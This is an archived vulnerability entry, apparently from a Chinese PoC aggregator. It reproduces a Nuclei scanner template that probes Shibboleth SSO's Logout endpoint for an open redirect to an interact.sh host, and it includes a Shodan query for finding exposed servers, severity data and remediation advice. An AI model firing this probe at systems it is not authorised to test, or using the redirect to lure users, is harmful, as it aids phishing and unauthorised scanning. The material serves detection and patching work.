---
title: 'shibboleth-open-redirect: Shibboleth SSO - Open Redirect'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Shibboleth Open Redirect
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/shibboleth-open-redirect.yaml
biupoc_url: https://poc.biu.life/ti/MAkkDvDuUVKGy75EzD1_aGnAiNRnvPUc4CWubTHb-DwauA8dcQJUt-K96gMZ2pvTU5h9Qd-jIqqrO_cKZQz1xqT0
references:
- https://www.tenable.com/plugins/was/115106
- https://www.ukfederation.org.uk/content/News/2023-01-10-Shibboleth-SP-Open-Redirect
- https://support.aaf.edu.au/support/solutions/articles/19000130194-is-your-sp-vulnerable-to-being-used-as-an-open-redirector
- http://shibboleth.net/pipermail/users/2019-October/045311.html
- https://detection.fyi/sublime-security/sublime-rules/open_redirect_shibboleth/
- https://cve.imfht.com/poc_detail/166e6d86c80cea656106cc7e5d6fa493fc68ac33
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.1
- https://blog.fraktal.fi/content-spoofing-vulnerability-in-shibboleth-service-provider-a6619404eaf1
---

# shibboleth-open-redirect: Shibboleth SSO - Open Redirect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/MAkkDvDuUVKGy75EzD1_aGnAiNRnvPUc4CWubTHb-DwauA8dcQJUt-K96gMZ2pvTU5h9Qd-jIqqrO_cKZQz1xqT0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Shibboleth Open Redirect
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Shibboleth SSO contains an open redirect vulnerability. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: shibboleth-open-redirect

info:
  name: Shibboleth SSO - Open Redirect
  author: aushack
  severity: medium
  description: |
    Shibboleth SSO contains an open redirect vulnerability. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.
  remediation: |
    Set the redirectLimit option documented in the references.
  reference:
    - https://shibboleth.atlassian.net/wiki/spaces/SP3/pages/2065334342/Sessions
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-601
  metadata:
    max-request: 1
    verified: true
    shodan-query: html:"Shibboleth"
  tags: redirect,shibboleth,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/Shibboleth.sso/Logout?return=https://{{randstr}}.interact.sh"

    matchers-condition: and
    matchers:
      - type: regex
        part: header
        regex:
          - '(?m)^(?:Location\s*?:\s*?)(?:https?:\/\/|\/\/|\/\\\\|\/\\)(?:[a-zA-Z0-9\-_\.@]*)interact\.sh\/?(\/|[^.].*)?$' # https://regex101.com/r/L403F0/1

      - type: status
        status:
          - 302
# digest: 4a0a00473045022100d06495aca6005ef5dcb1b32804ab1fbfd051465530bf29f56812940542883cdf02204d098d2db16cd8083bd049349b6feac782758e754c4afb9db07b59a822bf2dff:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_shibboleth-open-redirect-shibboleth-sso-open-redirect.yaml`](../../pocs/2025/2025_shibboleth-open-redirect-shibboleth-sso-open-redirect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/shibboleth-open-redirect.yaml
- https://www.tenable.com/plugins/was/115106
- https://www.ukfederation.org.uk/content/News/2023-01-10-Shibboleth-SP-Open-Redirect
- https://support.aaf.edu.au/support/solutions/articles/19000130194-is-your-sp-vulnerable-to-being-used-as-an-open-redirector
- http://shibboleth.net/pipermail/users/2019-October/045311.html
- https://detection.fyi/sublime-security/sublime-rules/open_redirect_shibboleth/
- https://cve.imfht.com/poc_detail/166e6d86c80cea656106cc7e5d6fa493fc68ac33
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.1
- https://blog.fraktal.fi/content-spoofing-vulnerability-in-shibboleth-service-provider-a6619404eaf1
